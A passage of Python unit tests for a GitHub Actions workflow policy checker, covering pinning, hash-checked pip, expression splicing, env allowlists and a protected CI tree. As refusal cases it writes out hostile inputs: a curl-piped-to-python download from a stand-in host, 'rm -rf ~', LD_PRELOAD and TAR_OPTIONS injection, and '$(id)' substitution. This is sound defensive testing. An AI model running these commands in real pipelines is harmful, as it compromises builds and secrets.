        for key in ("PATH", "RUSTC_WRAPPER", "SCCACHE_DIR", "LD_PRELOAD", "BASH_ENV", "NODE_OPTIONS",
                    "GITHUB_TOKEN", "RUNNER_TEMP", "CARGO_HOME", "lower_case", "A-B"):
            with self.subTest(key=key):
                self.allowlist(f"# header\nCI_JOB_BIN_NAME\n{key}\n")
                self.ci("steps:\n  - run: cargo build\n")
                self.assertRefused("github-env-allowlist.txt:3:", repr(key))

    def test_allowlist_refuses_keys_outside_the_job_shape(self) -> None:
        for key in ("BIN_NAME", "CI_JOB_", "CI_JOB_lower", "ci_job_x", "CI_JOBX", "X_CI_JOB_Y", "CI_JOB_A-B"):
            with self.subTest(key=key):
                self.allowlist(f"CI_JOB_BIN_NAME\n{key}\n")
                self.ci("steps:\n  - run: cargo build\n")
                self.assertRefused("github-env-allowlist.txt:2:", repr(key))

    def test_allowlist_duplicate_key_is_refused(self) -> None:
        self.allowlist("CI_JOB_BIN_NAME\nCI_JOB_BIN_NAME\n")
        self.ci("steps:\n  - run: cargo build\n")
        self.assertRefused("github-env-allowlist.txt:2:", "listed twice")

    def test_missing_allowlist_fails_closed(self) -> None:
        os.remove(os.path.join(self.fx.root, "ci", "github-env-allowlist.txt"))
        self.ci(f"steps:\n  - name: W\n    run: '{_HELPER_CALL} CI_JOB_BIN_NAME x'\n")
        errors = self.assertRefused("github-env-allowlist.txt", "cannot be read")
        self.assertTrue(any("'CI_JOB_BIN_NAME'" in e and "not in" in e for e in errors), errors)

    # ---- `uses:` pinned by content ---------------------------------------

    def test_unpinned_uses_forms_are_refused(self) -> None:
        for uses in (
            "actions/checkout@v7",
            "actions/checkout@main",
            "actions/checkout@3d3c42e",
            "actions/checkout@3D3C42E5AAC5BA805825DA76410C181273BA90B1",
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1x",
            "actions/checkout",
            "github/codeql-action/init@v3",
            "docker://alpine:3.20",
            "docker://alpine",
        ):
            with self.subTest(uses=uses):
                self.ci(f"steps:\n  - uses: {uses}\n")
                self.assertRefused(repr(uses), "not pinned by content")

    def test_pinned_uses_forms_pass(self) -> None:
        self.ci(
            f"steps:\n  - uses: actions/checkout@{_PINNED_SHA} # v7\n"
            f"  - uses: github/codeql-action/init@{_PINNED_SHA}\n"
            f"  - uses: docker://alpine@{_DIGEST}\n"
        )
        self.assertEqual(self.fx.errors(), [])

    def test_non_string_uses_is_refused(self) -> None:
        self.ci("steps:\n  - uses: [actions/checkout]\n")
        self.assertRefused("uses:", "a string")

    def test_unpinned_uses_inside_local_composite_is_refused(self) -> None:
        self.fx.composite("w", "runs:\n  using: composite\n  steps:\n    - uses: actions/checkout@v7\n")
        self.ci("steps:\n  - uses: ./.github/actions/w\n")
        self.assertRefused("./.github/actions/w/action.yml", "not pinned by content")

    def test_unpinned_job_images_are_refused(self) -> None:
        for body, needle in (
            ("container: rust:1\n", "job 'clippy' container image 'rust:1'"),
            ("container:\n  image: rust:1\n", "job 'clippy' container image 'rust:1'"),
            ("services:\n  db:\n    image: postgres:16\n", "service 'db' image 'postgres:16'"),
        ):
            with self.subTest(body=body):
                self.ci(body + "steps:\n  - run: cargo build\n")
                self.assertRefused(needle, "not pinned by sha256 digest")

    def test_digest_pinned_job_images_pass(self) -> None:
        self.ci(
            f"container:\n  image: rust@{_DIGEST}\n"
            f"services:\n  db:\n    image: postgres@{_DIGEST}\n"
            "steps:\n  - run: cargo build\n"
        )
        self.assertEqual(self.fx.errors(), [])

    # ---- pip: only the hash-checked shape --------------------------------

    def test_unhashed_pip_installs_are_refused(self) -> None:
        for run in (
            "pip install pyyaml",
            "python3 -m pip install --quiet pyyaml==6.0.3",
            "pip install -r .github/ci/requirements.txt",
            "pip install --require-hashes -r .github/ci/requirements.txt",
            "pip install --require-hashes --only-binary :all: -r r.txt pyyaml",
            "pip install --require-hashes --only-binary :all: --index-url https://x -r r.txt",
            "pip install --require-hashes --only-binary :all: -r r.txt --no-deps -e .",
            "PIP3 install pyyaml",
            "/usr/bin/pip3.12 install pyyaml",
            "cd x && pip install pyyaml",
            "pip3 --quiet install pyyaml",
            "pipx install pyyaml",
            "easy_install pyyaml",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:")

    def test_pip_install_across_line_continuation_is_refused(self) -> None:
        self.ci("steps:\n  - name: P\n    run: |\n      pip \\\n        install pyyaml\n")
        self.assertRefused("step 'P' run:", "outside the hash-checked shape")

    def test_pip_install_outside_the_one_requirements_file_is_refused(self) -> None:
        base = "pip install --require-hashes --only-binary :all:"
        for name, (run, needle) in {
            "same file twice": (f"{base} -r {_REQS} -r {_REQS}", "2 times, not exactly once"),
            "second file": (f"{base} -r {_REQS} -r other.txt", "'other.txt' is not"),
            "other file": (f"{base} -r r.txt", "'r.txt' is not"),
            "relative canonical file": (f"{base} -r .github/ci/requirements.txt", "is not"),
            "bare package": (f"{base} -r {_REQS} pyyaml", "'pyyaml' is outside"),
            "editable": (f"{base} -r {_REQS} -e .", "'-e' is outside"),
            "url": (f"{base} -r {_REQS} https://x/p.whl", "'https://x/p.whl' is outside"),
            "url requirements": (f"{base} -r https://x/r.txt", "'https://x/r.txt' is not"),
            "no requirements": (base, "lacks"),
        }.items():
            with self.subTest(name):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:", needle)

    def test_every_pip_spelling_is_seen(self) -> None:
        for run in (
            "python3 -m pip install pyyaml",
            "python3 -mpip install pyyaml",
            f"python3 -mpip install --require-hashes --only-binary :all: -r {_REQS}",
            "python3 -m  pip install pyyaml",
            "pip3.12 install pyyaml",
            "pipx run pyyaml",
            "easy_install pyyaml",
            "EASY_INSTALL pyyaml",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:")

    def test_canonical_hashed_pip_install_passes(self) -> None:
        for run in (
            f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}",
            "pip --version",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertEqual(self.fx.errors(), [])

    def test_hash_checked_install_outside_the_canonical_form_is_refused(self) -> None:
        for run, needle in (
            (f"python3 -m pip install --quiet --require-hashes --only-binary :all: -r {_REQS}", "'--quiet'"),
            (f"pip install --only-binary=:all: --require-hashes --requirement {_REQS}", "pip runs as"),
            (f"python3 -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}", "environment prefix"),
            (f"PIP_CONFIG_FILE=/dev/null python -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}", "pip runs as"),
            (f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --require-hashes --only-binary :all: -r {_REQS}", "not exactly"),
            (f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --isolated --only-binary :all: --require-hashes -r {_REQS}", "not exactly"),
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:", needle)


def _block(run: str) -> str:
    """A one-step job whose `run:` is `run` as a YAML literal block."""
    body = "".join(f"      {line}\n" for line in run.split("\n"))
    return f"steps:\n  - name: P\n    run: |\n{body}"


_CANONICAL_PIP = (
    "PIP_CONFIG_FILE=/dev/null python3 -m pip install --isolated --require-hashes "
    f"--only-binary :all: -r {_REQS}"
)


class TestTypedExpressionAndShellReads(unittest.TestCase):
    """Expression bodies are parsed, never regex-scanned; pip is one canonical
    command; shell words are judged after quote removal."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def assertRefused(self, *needles: str) -> list[str]:
        errors = self.fx.errors()
        self.assertTrue(any(all(n in e for n in needles) for e in errors), errors)
        return errors

    def run_refused(self, run: str, *needles: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertRefused("step 'P' run:", *needles)

    def run_accepted(self, run: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertEqual(self.fx.errors(), [])

    # ---- expression bodies end at the first `}}` outside a literal ------

    def test_close_braces_inside_a_literal_do_not_end_the_expression(self) -> None:
        for run in (
            "echo X=1 >> ${{ '}}' != '' && github.env }}",
            "echo ${{ ('}}' == 'x') || github.path }}",
            "echo ${{ '}}' != '' && env }}",
        ):
            self.run_refused(run, "written only through")

    def test_close_braces_inside_a_literal_outside_run_are_refused(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(f"steps:\n  - uses: some/action@{_PINNED_SHA}\n    with:\n      t: \"${{{{ '}}}}' && github.env }}}}\"\n"),
        )
        self.assertRefused("with.t", "written only through")

    def test_unterminated_expression_is_refused(self) -> None:
        self.run_refused("echo ${{ github.ref", "outside the expression grammar")
        self.run_refused("echo ${{ 'x }}", "outside the expression grammar")

    # ---- pip: one canonical env-isolated invocation ---------------------

    def test_pip_steered_through_env_or_config_is_refused(self) -> None:
        self.run_refused(
            "PIP_REQUIREMENT=/tmp/evil.txt python -m pip install --isolated --require-hashes "
            f"--only-binary :all: -r {_REQS}",
            "pip environment variable",
        )
        self.run_refused(f"PIP_REQUIREMENT=/tmp/evil.txt {_CANONICAL_PIP}", "pip environment variable")
        self.run_refused(
            "PIP_CONFIG_FILE=/tmp/p.conf python3 -m pip install --isolated --require-hashes "
            f"--only-binary :all: -r {_REQS}",
            "pip environment variable",
        )
        self.run_refused(
            "mkdir -p ~/.config/pip && printf '[global]\\nno-binary = :all:\\n' > ~/.config/pip/pip.conf",
            "pip config file",
        )

    def test_pip_env_key_at_every_scope_is_refused(self) -> None:
        step = f"steps:\n  - name: P\n    run: '{_CANONICAL_PIP}'\n"
        for name, doc in {
            "workflow": _ci(step, top="env:\n  PIP_REQUIREMENT: /tmp/evil.txt\n"),
            "job": _ci("env:\n  PIP_REQUIREMENT: /tmp/evil.txt\n" + step),
            "step": _ci(f"steps:\n  - name: P\n    env:\n      PIP_REQUIREMENT: /tmp/evil.txt\n    run: '{_CANONICAL_PIP}'\n"),
        }.items():
            with self.subTest(name):
                self.fx.workflow("ci.yml", doc)
                self.assertRefused("PIP_REQUIREMENT", "pip environment variable")

    def test_canonical_pip_install_passes(self) -> None:
        self.run_accepted(_CANONICAL_PIP)

    # ---- no runner-file name assembled across a splice ------------------

    def test_runner_file_name_assembled_across_an_expression_is_refused(self) -> None:
        for run in (
            "echo A=b >> \"$GITHUB_${{ 'ENV' }}\"",
            "echo A=b >> $GITHUB_${{ matrix.f }}",
            "echo A=b >> $GITHUB_${{ inputs.f }}",
            "echo A=b >> $GITHUB_${{ env.F }}",
            "echo A=b >> $${{ 'GITHUB_' }}ENV",
        ):
            self.run_refused(run, "splices")

    def test_expression_after_a_plain_word_is_refused(self) -> None:
        self.run_refused("cp target/release/ipe${{ matrix.ext }} dist/", "splices", "env:")
        self.run_refused("cargo nextest run --partition count:${{ matrix.shard }}/4", "splices", "env:")

    # ---- no `${{ }}` in any shell-text position ---------------------------

    _CONTEXTS = (
        "github.event.issue.title",
        "github.event.pull_request.head.ref",
        "github.head_ref",
        "github.event.comment.body",
        "inputs.tag",
        "needs.a.outputs.b",
        "steps.s.outputs.o",
        "matrix.x",
        "github.repository",
        "runner.temp",
    )

    def test_every_context_in_a_workflow_run_is_refused(self) -> None:
        for ctx in self._CONTEXTS:
            self.run_refused(f'echo "${{{{ {ctx} }}}}"', "splices", "shell text")

    def test_every_context_in_a_composite_run_is_refused(self) -> None:
        for ctx in self._CONTEXTS:
            with self.subTest(ctx=ctx):
                self.fx.composite(
                    "spl",
                    "name: spl\ndescription: d\nruns:\n  using: composite\n  steps:\n"
                    f"    - name: S\n      shell: bash\n      run: echo \"${{{{ {ctx} }}}}\"\n",
                )
                self.assertRefused("run:", "splices", "shell text")

    def test_expression_in_a_github_script_is_refused(self) -> None:
        for uses in ("actions/github-script", "Actions/GitHub-Script"):
            with self.subTest(uses=uses):
                self.fx.workflow(
                    "ci.yml",
                    _ci(
                        f"steps:\n  - name: P\n    uses: {uses}@{_PINNED_SHA}\n    with:\n"
                        "      script: |\n        core.info(`${{ github.event.issue.title }}`)\n"
                    ),
                )
                self.assertRefused("with.script", "splices", "shell text")

    def test_eval_in_run_is_refused(self) -> None:
        for run in ('eval "$X"', 'e""val "$X"', 'true && eval "$X"'):
            self.run_refused(run, "`eval`")

    def test_invoke_expression_in_run_is_refused(self) -> None:
        for run in ('Invoke-Expression $env:X', 'iex $env:X', 'IEX $env:X'):
            self.run_refused(run, "`eval`", "Invoke-Expression")

    def _vm_step(self, with_: str) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                f"steps:\n  - name: V\n    uses: vmactions/freebsd-vm@{_PINNED_SHA}\n"
                "    env:\n      TAG: ${{ github.head_ref }}\n"
                f"    with:\n      envs: 'TAG'\n      disable-cache: \"true\"\n{with_}"
            ),
        )

    def test_expression_in_an_action_shell_input_is_refused(self) -> None:
        for key in ("run", "prepare", "Run", "command"):
            for ctx in ("github.event.issue.title", "matrix.x"):
                with self.subTest(key=key, ctx=ctx):
                    self._vm_step(f"      {key}: echo \"${{{{ {ctx} }}}}\"\n")
                    self.assertRefused(f"with.{key}", "splices", "shell text", "with.envs")

    def test_eval_in_an_action_shell_input_is_refused(self) -> None:
        self._vm_step('      run: eval "$TAG"\n')
        self.assertRefused("with.run", "`eval`")

    def test_non_string_action_shell_input_is_refused(self) -> None:
        self._vm_step("      run: [a, b]\n")
        self.assertRefused("with.run:", "a string")

    def test_action_shell_input_reading_a_forwarded_env_passes(self) -> None:
        self._vm_step('      prepare: pkg install -y curl\n      run: echo "$TAG"\n')
        self.assertEqual(self.fx.errors(), [])

    def test_value_through_env_passes(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                "steps:\n  - name: P\n    env:\n      TAG: \"${{ github.event.inputs.tag }}\"\n"
                "    run: gh release upload \"$TAG\"\n"
            ),
        )
        self.assertEqual(self.fx.errors(), [])
        self.fx.workflow(
            "ci.yml",
            _ci(
                "steps:\n  - name: P\n    shell: pwsh\n    env:\n      TAG: \"${{ inputs.tag }}\"\n"
                "    run: Write-Output $env:TAG\n"
            ),
        )
        self.assertEqual(self.fx.errors(), [])

    def test_expression_outside_shell_text_passes(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                "runs-on: ${{ matrix.os }}\nsteps:\n"
                "  - name: ${{ matrix.x }}\n    if: ${{ github.event_name == 'push' }}\n"
                "    env:\n      X: ${{ github.head_ref }}\n    run: echo \"$X\"\n"
                f"  - uses: some/action@{_PINNED_SHA}\n    with:\n      ref: ${{{{ github.head_ref }}}}\n"
                f"  - uses: actions/github-script@{_PINNED_SHA}\n    env:\n      T: ${{{{ github.event.issue.title }}}}\n"
                "    with:\n      script: core.info(process.env.T)\n"
            ).replace("    runs-on: ubuntu-latest\n", "", 1),
        )
        self.assertEqual(self.fx.errors(), [])

    # ---- defence in depth: shadowing, protected tree, installers --------

    def test_shell_function_or_alias_is_refused(self) -> None:
        for run in (
            "bash() { true; }",
            "sh () { true; }",
            "function bash { true; }",
            "alias bash=true",
            "shopt -s expand_aliases",
        ):
            self.run_refused(run, "shell function or alias")

    def test_write_into_the_protected_tree_is_refused(self) -> None:
        for run in (
            "echo x > .github/ci/requirements.txt",
            "echo x >> \"$GITHUB_WORKSPACE/.github/ci/requirements.txt\"",
            "echo x > \".github/\"ci/requirements.txt",
            "echo x > .GitHub/CI/requirements.txt",
            "cp /tmp/r .github/ci/requirements.txt",
            "cp /tmp/r .github/c*/requirements.txt",
            "sed -i s/a/b/ .github/ci/verify-manifest.py",
            "curl -o .github/ci/strict_yaml.py https://x",
            "tee .github/ci/x < /tmp/y",
            "rm -rf .github",
            "git checkout HEAD~1 -- .github/ci",
            "bash -c 'cp /tmp/r .github/ci/requirements.txt'",
            "bash <<'EOF'\ncp /tmp/r x\nEOF",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_executing_or_reading_the_protected_tree_passes(self) -> None:
        self.run_accepted("python3 .github/ci/verify-manifest.py")
        self.run_accepted(".github/ci/artifact-guard.sh")

    def test_free_form_step_naming_the_tree_is_refused(self) -> None:
        for run in (
            "jq . .github/ci/deterministic-checks.json > /tmp/out.json",
            "python3 - <<'PY'\nimport sys\nsys.path.insert(0, \".github/ci\")\n"
            "def main():\n    open(\".github/ci/x\")\nmain()\nPY",
        ):
            with self.subTest(run=run):
                self.fx.workflow("ci.yml", _ci(_block(run)))
                self.assertRefused("step 'P' names", "but is not itself one of")

    def test_installers_outside_pip_hash_checking_are_refused(self) -> None:
        for run in (
            "uv pip install pyyaml",
            "uv tool install ruff",
            "pipx install pyyaml",
            "python3 setup.py install",
            "easy_install pyyaml",
        ):
            self.run_refused(run)

    def test_quote_split_legacy_command_is_refused(self) -> None:
        self.run_refused('echo "::set-""env name=A::b"', "written only through")


_CHECKOUT = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
_SETUP_PY = "actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0"
_TOOL = "python3 .github/ci/verify-manifest.py"
_LIVE_PIP = verify_manifest.CANONICAL_PIP_INSTALL


def _job(steps: str, *, runs_on: str = "ubuntu-latest", job: str = "", top: str = "") -> str:
    """A one-job workflow (job id `t`) whose steps are the YAML `steps`."""
    return (
        "name: t\non: push\n" + top + "jobs:\n  t:\n"
        f"    runs-on: {runs_on}\n" + textwrap.indent(job, "    ")
        + "    steps:\n" + textwrap.indent(steps, "      ")
    )


def _block_step(name: str, run: str) -> str:
    """A step whose `run:` is `run` as a YAML literal block."""
    return f"- name: {name}\n  run: |\n" + textwrap.indent(run, "    ") + "\n"


def _run(name: str, run: str, extra: str = "") -> str:
    return f"- name: {name}\n  run: {json.dumps(run)}\n" + textwrap.indent(extra, "  ")


class TestToolOrderingAndClosedShells(unittest.TestCase):
    """The ordering rule: a step naming `.github/ci/**` runs only after
    closed pre-tool shapes, on a fresh GitHub-hosted runner; `shell:` is a
    closed set; pip is judged after quote removal; a shell runs only text
    the check reads."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def assertRefused(self, *needles: str) -> list[str]:
        errors = self.fx.errors()
        self.assertTrue(any(all(n in e for n in needles) for e in errors), errors)
        return errors

    def job_refused(self, steps: str, *needles: str, **kw: str) -> None:
        with self.subTest(steps=steps, **kw):
            self.fx.workflow("t.yml", _job(steps, **kw))
            self.assertRefused(*needles)

    def job_accepted(self, steps: str, **kw: str) -> None:
        with self.subTest(steps=steps, **kw):
            self.fx.workflow("t.yml", _job(steps, **kw))
            self.assertEqual(self.fx.errors(), [])

    def run_refused(self, run: str, *needles: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertRefused("step 'P' run:", *needles)

    def run_accepted(self, run: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertEqual(self.fx.errors(), [])

    # ---- ordering: closed pre-tool shapes, then the tool ----------------

    def test_closed_pre_tool_shapes_then_the_tool_pass(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n    persist-credentials: false\n"
            f"- uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n"
            + _run("Pip", _LIVE_PIP)
            + _run("Verify", _TOOL)
            + _run("Guard", ".github/ci/artifact-guard.sh")
        )

    def test_helper_call_after_a_build_step_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n"
            + _run("Build", "cargo build")
            + _run("Env", 'bash "$GITHUB_WORKSPACE/.github/ci/github-env.sh" CI_JOB_BIN_NAME ipe')
        )

    def test_tool_after_a_free_form_step_is_refused(self) -> None:
        for pre in (
            "echo hi",
            "cargo build",
            "d=.git; cp /tmp/e ${d}hub/ci/verify-manifest.py",
            "cd .github; cp /tmp/e ci/verify-manifest.py",
            "python3 -c 'open(\".github/ci/x\",\"w\")'",
            "tar xf /tmp/evil.tar",
            "git checkout HEAD~1 -- .",
            "find . -name x -exec cp /tmp/e {} ';'",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Pre", pre) + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'", "outside the closed pre-tool shapes",
            )

    def test_tool_after_an_action_outside_the_closed_shapes_is_refused(self) -> None:
        for pre in (
            "- name: Pre\n  uses: actions/checkout@v4\n",
            f"- name: Pre\n  uses: actions/checkout@{_PINNED_SHA}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    ref: evil\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n    cache: pip\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n    mirror: https://evil.example\n",
            f"- name: Pre\n  uses: actions/setup-python@{_PINNED_SHA}\n  with:\n    python-version: '3.12'\n",
            f"- name: Pre\n  uses: some/action@{_PINNED_SHA}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  env:\n    PYTHONPATH: /tmp\n",
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    def test_tool_runner_outside_fresh_hosted_labels_is_refused(self) -> None:
        for runs_on in (
            "self-hosted", "'${{ matrix.os }}'", "[self-hosted, linux]", "my-ubuntu-latest",
            "windows-latest", "macos-latest", "ubuntu-latest-evil",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "not one literal GitHub-hosted Ubuntu label", runs_on=runs_on,
            )

    def test_tool_job_with_a_container_or_services_is_refused(self) -> None:
        for key in ("container", "services"):
            body = "container: node@sha256:" + "0" * 64 + "\n" if key == "container" else (
                "services:\n  db:\n    image: postgres@sha256:" + "0" * 64 + "\n"
            )
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), f"with a job {key}:", job=body,
            )

    def test_tool_under_a_working_directory_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "working-directory: sub\n"),
            "under a working-directory:",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
            "job defaults.run.working-directory", job="defaults:\n  run:\n    working-directory: sub\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
            "workflow defaults.run.working-directory", top="defaults:\n  run:\n    working-directory: sub\n",
        )

    def test_tool_under_an_interpreter_steering_env_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  PYTHONPATH: /tmp/evil\n"),
            "step 'Verify'", "PYTHONPATH",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "job env", "PYTHONPATH",
            job="env:\n  PYTHONPATH: /tmp/evil\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "workflow env", "LD_PRELOAD",
            top="env:\n  LD_PRELOAD: /tmp/evil.so\n",
        )

    def test_tool_job_rust_env_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  GH_TOKEN: x\n"),
            job="env:\n  REPO: x\n",
            top="env:\n  CARGO_TERM_COLOR: always\n  CARGO_INCREMENTAL: '0'\n",
        )

    # ---- a step naming the tree is itself a closed shape ----------------

    def test_tool_step_that_is_not_a_pure_tool_run_is_refused(self) -> None:
        for run in (
            "./tools/x.sh; python3 .github/ci/verify-manifest.py",
            "make\npython3 .github/ci/verify-manifest.py",
            "curl -s https://e.x/p | python3 -\npython3 .github/ci/verify-manifest.py",
            "python3 -c \"open('.git'+'hub/ci/verify-manifest.py','w').write('')\"\n"
            "python3 .github/ci/verify-manifest.py",
            "python3 .github/ci/verify-manifest.py ${{ needs.a.outputs.b }}",
            "python3 .github/ci/verify-manifest.py\n-rf",
            "python3 .github/ci/verify-manifest.py\nrm -rf ~",
            "python3 .github/ci/nope.py",
            "python3 .github/ci/artifact-guard.sh",
            "bash .github/ci/verify-manifest.py",
            "python3 .github/ci/../ci/verify-manifest.py",
            "python3 .github/ci/verify-manifest.py > /tmp/o",
            "python3 .github/ci/verify-manifest.py --x=$(id)",
        ):
            with self.subTest(run=run):
                self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + _block_step("Verify", run)))
                self.assertRefused("step 'Verify' names", "but is not itself one of")

    def test_free_form_step_before_the_tool_is_refused(self) -> None:
        for pre in (
            "curl -s https://e.x/p | python3 -",
            "python3 -c \"open('.git'+'hub/ci/verify-manifest.py','w').write('')\"",
            "make",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _block_step("Pre", pre) + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'",
            )

    def test_pure_tool_runs_pass(self) -> None:
        for run in (
            "python3 .github/ci/verify-manifest.py",
            "bash .github/ci/artifact-guard.sh",
            ".github/ci/artifact-guard.sh",
        ):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", run))

    def test_unlisted_tool_argv_is_no_tool_run(self) -> None:
        for run in ("python3 .github/ci/verify-manifest.py -v --strict", "python3 .github/ci/rerun_policy.py --x"):
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", run), "step 'Verify'", "closed pre-tool shapes")

    # ---- env is one allowlist ------------------------------------------

    def test_env_outside_the_tool_allowlist_is_refused(self) -> None:
        for steps, kw, needles in (
            (
                f"- uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n  env:\n    TAR_OPTIONS: --to-command=sh\n"
                + _run("Verify", _TOOL),
                {}, ("step 'Verify'", "after step"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                {"job": "env:\n  TAR_OPTIONS: --to-command=sh\n"}, ("job env", "TAR_OPTIONS"),
            ),
            (
                f"- uses: {_CHECKOUT}\n- uses: {_CHECKOUT}\n  env:\n    XDG_CONFIG_HOME: /tmp/x\n"
                + _run("Verify", _TOOL),
                {}, ("step 'Verify'", "after step"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Pip", _LIVE_PIP, "env:\n  OPENSSL_CONF: /tmp/o\n")
                + _run("Verify", _TOOL),
                {}, ("step 'Pip'", "not itself one of"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  OPENSSL_CONF: /tmp/o\n"),
                {}, ("step 'Verify'", "OPENSSL_CONF"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  GCONV_PATH: /tmp/g\n"),
                {}, ("step 'Verify'", "GCONV_PATH"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                {"job": "env:\n  CARGO_TERM_COLOR: always\n"}, ("job env", "CARGO_TERM_COLOR"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  gh_token: x\n"),
                {}, ("step 'Verify'", "gh_token"),
            ),
        ):
            self.job_refused(steps, *needles, **kw)

    # ---- no path spelling or working directory reaches the tree unnamed --

    def test_backslash_tree_path_on_windows_is_refused(self) -> None:
        steps = f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 .github\\ci\\verify-manifest.py", "shell: pwsh\n")
        self.job_refused(steps, "step 'Verify' names", "but is not itself one of", runs_on="windows-latest")
        self.job_refused(steps, "not one literal GitHub-hosted Ubuntu label", runs_on="windows-latest")

    def test_working_directory_with_a_github_component_is_refused(self) -> None:
        for wd in (".github", "./.GitHub/", "sub/../.github", ".github\\ci", "${{ env.D }}", "$HOME"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py", f"working-directory: {json.dumps(wd)}\n"),
                "step 'Verify' working-directory:", "refused",
            )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py"),
            "job 't' defaults.run.working-directory '.github'", job="defaults:\n  run:\n    working-directory: .github\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py"),
            "t.yml defaults.run.working-directory '.github'", top="defaults:\n  run:\n    working-directory: .github\n",
        )

    def test_working_directory_symlinked_to_the_tree_is_refused(self) -> None:
        os.symlink(".github", os.path.join(self.fx.repo, "gh"))
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py", "working-directory: gh\n"),
            "resolves on disk to a .github component",
        )

    def test_plain_working_directory_outside_a_tool_job_passes(self) -> None:
        self.job_accepted(_run("Build", "cargo build", "working-directory: src\n"))

    def test_composite_step_naming_the_tree_is_refused(self) -> None:
        self.fx.composite(
            "w", "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: python3 .github/ci/verify-manifest.py\n",
        )
        self.job_refused(f"- uses: {_CHECKOUT}\n- uses: ./.github/actions/w\n", "a composite step runs wherever")

    def test_regex_dot_star_is_not_a_tree_reference(self) -> None:
        self.job_accepted(_run("Build", "cargo build") + _run("Grep", "grep -E '.*/ci' x.txt"))

    # ---- shell: is a closed set ----------------------------------------

    def test_step_shell_outside_the_closed_set_is_refused(self) -> None:
        for shell in ("bash -c 'cp /tmp/e .github/ci/x; bash {0}'", "python {0}", "sh", "bash {0}", "cmd"):
            with self.subTest(shell=shell):
